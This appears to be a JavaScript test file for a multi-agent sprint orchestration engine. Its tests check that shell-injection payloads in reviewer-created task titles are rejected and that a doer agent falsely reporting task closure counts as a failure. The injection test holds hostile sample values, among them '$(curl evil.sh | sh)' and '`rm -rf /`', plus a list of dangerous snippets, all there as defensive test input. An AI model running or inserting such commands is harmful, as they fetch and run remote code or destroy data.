import { test } from 'node:test';
import assert from 'node:assert/strict';
import { runCmd, runDevelopLoopScenario, withScenarioMarkers } from './helpers/mock-sprint-harness.mjs';
import { getSeCommands } from '../fleet-sprint/se-os-commands.mjs';
import { SPRINT_ANALYSIS_EXCLUDE_PATTERN } from '../fleet-sprint/phases/harvest.mjs';
import { VCS_PAYLOAD_SUBDIR } from '../fleet-sprint/vcs-payload.mjs';
import { BEADS_RECOMPUTE_BLOCKED_MARKER } from '../fleet-sprint/beads-identity-check.mjs';

const check = (cond, msg) => assert.ok(cond, msg);
const HARVEST_GIT_EXCLUDE = getSeCommands({ os: 'linux', shell: 'bash' }).ensureGitExcluded(SPRINT_ANALYSIS_EXCLUDE_PATTERN);
// The engine's git-exclude of the VCS request-body staging directory
// (vcs-payload.mjs): a constant engine script, no sprint-derived text.
const VCS_PAYLOAD_GIT_EXCLUDE = getSeCommands({ os: 'linux', shell: '' }).ensureGitExcluded(`${VCS_PAYLOAD_SUBDIR}/`);
// The one-time is_blocked repair's git-exclude of its marker (ensureBlockedRecomputed):
// a constant engine script, no sprint-derived text.
const RECOMPUTE_MARKER_GIT_EXCLUDE = getSeCommands({ os: 'linux', shell: '' }).ensureGitExcluded(BEADS_RECOMPUTE_BLOCKED_MARKER);

// =============================================================================
// apra-fleet-unw2.3 (N3): reviewer-authored newTasks containing shell-
// injection-style payloads ($(...), backticks, a trailing backslash) and
// a bogus priority must be REJECTED before ever reaching `command()` --
// and rejection must be non-fatal (the sprint completes normally).
//
// apra-fleet-eft.56.1: `title` is still interpolated inline into the `bd
// create "..."` command string, so shell-injection-style payloads in TITLE
// are still rejected. `description` is no longer shell-interpolated at all
// (it's written to a local temp file and passed via `bd create
// --body-file`), so a description containing the same dangerous-looking
// text is now legitimately ACCEPTED -- the payload lands only in the body
// file, never in a dispatched command() string.
// =============================================================================
test('mock sprint: malicious reviewer newTasks are rejected without aborting the sprint', async () => {
    await withScenarioMarkers('injection (malicious newTasks)', async () => {
        console.log('Running mock sprint scenario (malicious reviewer newTasks are rejected, sprint continues)...');
        const injection = await runDevelopLoopScenario('injection', {
            members: ['local'],
            taskSpecs: [
                { title: 'Task: Injection target' },
            ],
            reviewerHandler: async ({ reviewRound: rRound }) => {
                if (rRound === 1) {
                    return {
                        content: [{
                            text: JSON.stringify({
                                verdict: 'APPROVED',
                                notes: 'Approved, but flagging follow-up work.',
                                reopenIds: [],
                                newTasks: [
                                    // $(...) command substitution in the title.
                                    { title: 'Fix auth $(curl evil.sh | sh)', description: 'Safe description.', priority: 'P2' },
                                    // apra-fleet-vk0a: a backtick in the title is sanitized
                                    // (rewritten to a single quote), not rejected -- this
                                    // newTask must still be created, with the sanitized title.
                                    { title: 'Run `whoami` and report', description: 'Safe description.', priority: 'P1' },
                                    // Trailing backslash (closing-quote-escape trick) in the title.
                                    { title: 'Looks safe but ends in backslash\\', description: 'Safe description.', priority: 'P3' },
                                    // Bogus priority values (typed field must be P0-P4 exactly).
                                    { title: 'Safe title two', description: 'Safe description two.', priority: 'urgent' },
                                    { title: 'Safe title three', description: 'Safe description three.', priority: 'P99' },
                                    { title: 'Safe title four', description: 'Safe description four.', priority: '' },
                                    // One genuinely safe newTask, to prove the allowlist
                                    // is not just rejecting everything.
                                    { title: 'Add retry logic for 401s', description: 'Per review notes: add up to 3 retries.', priority: 'P2' },
                                    // apra-fleet-eft.56.1: a dangerous-looking DESCRIPTION
                                    // (backtick + $(...)) with a SAFE title must now be
                                    // ACCEPTED and created -- description is no longer
                                    // shell-interpolated, so this is no longer an injection
                                    // risk, and legitimate technical findings must not be
                                    // silently dropped.
                                    { title: 'Description has dangerous-looking chars', description: 'Do the thing `rm -rf /` via $(curl evil.sh | sh) after merge.', priority: 'P1' },
                                ],
                            })
                        }]
                    };
                }
                return { content: [{ text: JSON.stringify({ verdict: 'APPROVED', notes: 'Nothing further.', reopenIds: [], newTasks: [] }) }] };
            },
        });
        check(!injection.error, `Injection scenario should not error (rejection must be non-fatal): ${injection.error ? injection.error.message : ''}`);
        check(
            injection.result && (injection.result.status === 'success' || injection.result.status === 'failed'),
            `Injection scenario should still resolve to a real final result (sprint continued), got: ${JSON.stringify(injection.result)}`
        );
        const DANGEROUS_SNIPPETS = ['$(curl', '`rm -rf /`', 'backslash\\"'];
        for (const cmd of injection.commandLog) {
            // The Harvest phase's engine-built git-exclude script (constant
            // pattern, no sprint-derived text) is the one exact exemption.
            if (cmd === HARVEST_GIT_EXCLUDE) continue;
            if (cmd === VCS_PAYLOAD_GIT_EXCLUDE) continue;
            if (cmd === RECOMPUTE_MARKER_GIT_EXCLUDE) continue;
            for (const snippet of DANGEROUS_SNIPPETS) {
                check(
                    !cmd.includes(snippet),
                    `Dangerous payload '${snippet}' must never reach command() (found in: ${cmd})`
                );
            }
            check(!cmd.includes('$('), `No dispatched command should ever contain '$(' (found in: ${cmd})`);
            check(!/`/.test(cmd), `No dispatched command should ever contain a backtick (found in: ${cmd})`);
        }
        check(
            !injection.commandLog.some((c) => c.startsWith('bd create') && c.includes('-p "urgent"')),
            `A bogus priority 'urgent' must never reach a dispatched bd create command, commandLog: ${JSON.stringify(injection.commandLog)}`
        );
        check(
            !injection.commandLog.some((c) => c.startsWith('bd create') && c.includes('-p "P99"')),
            `A bogus priority 'P99' must never reach a dispatched bd create command, commandLog: ${JSON.stringify(injection.commandLog)}`
        );
        check(
            injection.commandLog.some((c) => c.startsWith('bd create') && c.includes('Add retry logic for 401s')),
            `Expected the one genuinely safe newTask to still be created via bd create, commandLog: ${JSON.stringify(injection.commandLog)}`
        );
        // apra-fleet-vk0a: the backtick-title newTask is sanitized (backtick
        // -> single quote), not rejected, so it must be created too, with the
        // sanitized title -- never the raw backtick text.
        check(
            injection.commandLog.some((c) => c.startsWith('bd create') && c.includes("Run 'whoami' and report")),
            `Expected the backtick-title newTask to still be created via bd create with its title sanitized, commandLog: ${JSON.stringify(injection.commandLog)}`
        );
        // apra-fleet-eft.56.1: the dangerous-looking-DESCRIPTION newTask must
        // now be created too (safe title, and description is no longer
        // shell-interpolated) -- via `--body-file`, never `-d "..."` with the
        // raw description inline.
        check(
            injection.commandLog.some((c) => c.startsWith('bd create') && c.includes('Description has dangerous-looking chars') && c.includes('--body-file')),
            `Expected the dangerous-looking-description newTask to still be created via bd create --body-file, commandLog: ${JSON.stringify(injection.commandLog)}`
        );
        // apra-fleet-vk0a: 5, not 6 -- the backtick-title newTask is now
        // sanitized and created rather than rejected (see above).
        check(
            injection.logs.filter((m) => m.includes('REJECTED (not sent to bd create)')).length >= 5,
            `Expected at least 5 "REJECTED (not sent to bd create)" log lines (one per unsafe newTask), logs: ${JSON.stringify(injection.logs)}`
        );
    });
});

// =============================================================================
// apra-fleet-unw.16 acceptance criterion 4: doer "lies" (success text,
// bead never actually closed) is treated as a FAILURE, not a success
// =============================================================================
test('mock sprint: a doer that lies about closing a bead is treated as a failure', async () => {
    await withScenarioMarkers('liar (doer lies)', async () => {
        console.log('Running mock sprint scenario (doer lies about closing a bead)...');
        const liar = await runDevelopLoopScenario('liar', {
            members: ['local'],
            taskSpecs: [
                { title: 'Task: Lied about closing' },
            ],
            doerHandler: async ({ opts }) => {
                const match = opts.prompt.match(/Assigned bead ids \(comma-separated\):\s*(.+)/);
                const ids = match ? match[1].split(',').map((s) => s.trim()).filter(Boolean) : [];
                // Deliberately do NOT call `bd close` -- report success anyway.
                return {
                    content: [{
                        text: JSON.stringify({ status: 'VERIFY', closedIds: ids, notes: 'All done, closed successfully!' })
                    }]
                };
            },
        });
        check(!liar.error, `Doer-lies scenario should not error: ${liar.error ? liar.error.message : ''}`);
        const liedTaskId = liar.tasks.find((t) => t.title === 'Task: Lied about closing').id;
        check(
            liar.finalBeadsById.get(liedTaskId) && liar.finalBeadsById.get(liedTaskId).status !== 'closed',
            `Expected the bead the doer lied about to remain open, got: ${JSON.stringify(liar.finalBeadsById.get(liedTaskId))}`
        );
        check(
            liar.logs.some((m) => m.includes('treating streak as FAILED') && m.includes(liedTaskId)),
            `Expected a "treating streak as FAILED" log line naming '${liedTaskId}' despite the doer's success-looking report, logs: ${JSON.stringify(liar.logs)}`
        );
    });
});

// =============================================================================
// apra-fleet-unw.16 acceptance criterion 2: doer failure isolation + retry
// =============================================================================
// One task's doer ALWAYS throws (both the original dispatch and the
// one retry); a sibling, independent task's doer succeeds normally.
// Expect: (a) engine.executeFile() still resolves (parallel()'s
// continueOnError:true isolates the failing streak instead of aborting
// the whole cycle), (b) the sibling bead closes normally, (c) the
// failing bead's doer was dispatched exactly twice (original + one
// retry, no more), (d) the failing bead never closes.
test('mock sprint: a doer that always throws is isolated; sibling streak still completes', async () => {
    await withScenarioMarkers('isolation (doer streak throws)', async () => {
        console.log('Running mock sprint scenario (doer streak throws, sibling completes)...');
        const isolation = await runDevelopLoopScenario('isolation', {
            members: ['local'],
            taskSpecs: [
                { title: 'Task: Always throws' },
                { title: 'Task: Always succeeds' },
            ],
            doerHandler: async ({ opts, tempDir: td, epicBead: epic }) => {
                const match = opts.prompt.match(/Assigned bead ids \(comma-separated\):\s*(.+)/);
                const ids = match ? match[1].split(',').map((s) => s.trim()).filter(Boolean) : [];
                const listRes = JSON.parse((await runCmd('bd list --json', td)).stdout || '[]');
                const throwsTask = listRes.find((b) => b.title === 'Task: Always throws');
                if (throwsTask && ids.includes(throwsTask.id)) {
                    throw new Error(`mock doer failure for bead ${throwsTask.id}`);
                }
                for (const id of ids) {
                    await runCmd(`bd close ${id}`, td);
                }
                return { content: [{ text: JSON.stringify({ status: 'VERIFY', closedIds: ids, notes: 'Closed successfully.' }) }] };
            },
            reviewerHandler: async () => ({
                content: [{ text: JSON.stringify({ verdict: 'APPROVED', notes: 'Approved whatever closed.', reopenIds: [], newTasks: [] }) }]
            }),
        });
        check(!isolation.error, `Doer-failure-isolation scenario should not abort the whole sprint: ${isolation.error ? isolation.error.message : ''}`);
        // apra-fleet-unw.17 (A5/A6): the always-throwing bead never closes, so
        // it remains an open goal-priority bead at Finalization -- the
        // evidence-based final verdict now correctly reports FAIL (status:
        // 'failed') for this scenario instead of the old blanket 'success'.
        // The important property under test here is isolation (the sprint
        // resolves at all, rather than rejecting/throwing), not that an
        // unclosed bead is rubber-stamped as a pass.
        check(isolation.result && isolation.result.status === 'failed', `Doer-failure-isolation scenario should resolve with a FAIL verdict (one bead never closed): ${JSON.stringify(isolation.result)}`);
        const throwsTaskId = isolation.tasks.find((t) => t.title === 'Task: Always throws').id;
        const succeedsTaskId = isolation.tasks.find((t) => t.title === 'Task: Always succeeds').id;
        // The always-throwing bead is never closed, so it stays `ready` and is
        // re-picked up every subsequent dev round (the loop's own 3-round cap,
        // untouched by apra-fleet-unw.16 -- out of scope, see unw.17): 1
        // original + 1 retry per round, for 3 rounds = 6 total dispatches. The
        // key property under test isn't the absolute count but that it's an
        // exact multiple of 2 (every dispatch was retried exactly once, never
        // more, never left un-retried) and that the sibling only ever needed
        // one attempt.
        const throwsDispatchCount = isolation.dispatched.filter((d) => d.agent === 'doer' && d.prompt.includes(throwsTaskId)).length;
        check(throwsDispatchCount === 6, `Expected the always-throwing streak to be dispatched exactly 6 times (1 original + 1 retry, across 3 dev rounds), got ${throwsDispatchCount}`);
        const succeedsDispatchCount = isolation.dispatched.filter((d) => d.agent === 'doer' && d.prompt.includes(succeedsTaskId)).length;
        check(succeedsDispatchCount === 1, `Expected the sibling streak to be dispatched exactly once (no throw, no retry needed), got ${succeedsDispatchCount}`);
        check(
            isolation.finalBeadsById.get(succeedsTaskId) && isolation.finalBeadsById.get(succeedsTaskId).status === 'closed',
            `Expected sibling bead '${succeedsTaskId}' to be closed despite the sibling streak throwing, got: ${JSON.stringify(isolation.finalBeadsById.get(succeedsTaskId))}`
        );
        check(
            isolation.finalBeadsById.get(throwsTaskId) && isolation.finalBeadsById.get(throwsTaskId).status !== 'closed',
            `Expected the always-throwing bead '${throwsTaskId}' to remain open (never closed), got: ${JSON.stringify(isolation.finalBeadsById.get(throwsTaskId))}`
        );
        check(
            // apra-fleet-3swo.5.7: engine wording -- the attempt number
            // replaces "Retrying once".
            isolation.logs.some((m) => m.includes('Retrying (attempt 2 of 2)')),
            `Expected a "Retrying once" log line for the failed streak, logs: ${JSON.stringify(isolation.logs)}`
        );
    });
});

// =============================================================================
// apra-fleet-unw.17 (A5) acceptance criterion 1: an orphaned in_progress
// bead must NOT be read as sprint success
// =============================================================================
// Root-cause regression test for the exact A5 bug: `bd list --ready == []`
// used to be equated with "the sprint is done", even when a bead was
// left permanently in_progress/blocked (never picked up by any doer
// because it's not in `--ready`). Here one task is force-set to
// `in_progress` before the sprint runs (simulating an orphaned bead --
// e.g. a doer that claimed it in an earlier, now-dead run); a sibling,
// independent task closes normally.
//
// The pre-sprint stale-claim check reclaims that pre-launch claim even
// though the sibling is ready (GitHub #715), so the bead is dispatched --
// and this scenario's doer claims it again and stops, leaving it
// in_progress at the end of the single cycle. That is still the A5 shape:
// the sprint must complete (not throw) but its evidence-based final verdict
// must be FAIL, and the workflow's returned status must be 'failed', not a
// blanket 'success'.
test('mock sprint: an orphaned in_progress bead must not be read as sprint success', async () => {
    await withScenarioMarkers('orphaned (orphaned in_progress)', async () => {
        console.log('Running mock sprint scenario (orphaned in_progress bead -> not success)...');
        let orphanedId = null;
        const orphaned = await runDevelopLoopScenario('orphaned', {
            members: ['local'],
            taskSpecs: [
                { title: 'Task: Orphaned in_progress' },
                { title: 'Task: Closes normally (orphaned scenario)' },
            ],
            maxCycles: 1,
            beforeSprint: async ({ tempDir: td, tasks: ts }) => {
                const orphanedTask = ts.find((t) => t.title === 'Task: Orphaned in_progress');
                orphanedId = orphanedTask.id;
                await runCmd(`bd update ${orphanedTask.id} --status=in_progress`, td);
            },
            doerHandler: async ({ opts, tempDir: td, runCmd: run }) => {
                const match = opts.prompt.match(/Assigned bead ids \(comma-separated\):\s*(.+)/);
                const ids = match ? match[1].split(',').map((s) => s.trim()).filter(Boolean) : [];
                const closedIds = [];
                for (const id of ids) {
                    if (id === orphanedId) {
                        // Claims it again and stops: orphaned once more.
                        await run(`bd update ${id} --status=in_progress`, td);
                        continue;
                    }
                    await run(`bd close ${id}`, td);
                    closedIds.push(id);
                }
                // A left-open report, not BLOCKED: a BLOCKED bead is set aside for
                // the run and would end it as SPRINT_STALLED at once.
                return { content: [{ text: JSON.stringify({ status: 'VERIFY', closedIds, notes: 'Scenario doer.' }) }] };
            },
        });
        check(!orphaned.error, `Orphaned-bead scenario should not throw/reject: ${orphaned.error ? orphaned.error.message : ''}`);
        check(
            orphaned.result && orphaned.result.status !== 'success',
            `Orphaned in_progress bead must NOT be read as sprint success (A5 dead code path), got: ${JSON.stringify(orphaned.result)}`
        );
        check(
            orphaned.result && orphaned.result.verdict === 'FAIL',
            `Expected the evidence-based final verdict to be FAIL, got: ${JSON.stringify(orphaned.result)}`
        );
        const closesNormallyId = orphaned.tasks.find((t) => t.title === 'Task: Closes normally (orphaned scenario)').id;
        check(
            orphaned.finalBeadsById.get(closesNormallyId) && orphaned.finalBeadsById.get(closesNormallyId).status === 'closed',
            `Expected the sibling (non-orphaned) bead to still close normally, got: ${JSON.stringify(orphaned.finalBeadsById.get(closesNormallyId))}`
        );
        const orphanedTaskId = orphaned.tasks.find((t) => t.title === 'Task: Orphaned in_progress').id;
        check(
            orphaned.logs.some((m) => m.startsWith('Pre-sprint self-heal') && m.includes(`${orphanedTaskId} is stuck`)),
            `Expected the pre-sprint stale-claim check to reclaim ${orphanedTaskId} even though the sibling was ready, logs: ${JSON.stringify(orphaned.logs)}`
        );
        check(
            orphaned.finalBeadsById.get(orphanedTaskId) && orphaned.finalBeadsById.get(orphanedTaskId).status === 'in_progress',
            `Expected the orphaned bead to end in_progress (re-claimed by the doer), got: ${JSON.stringify(orphaned.finalBeadsById.get(orphanedTaskId))}`
        );
    });
});
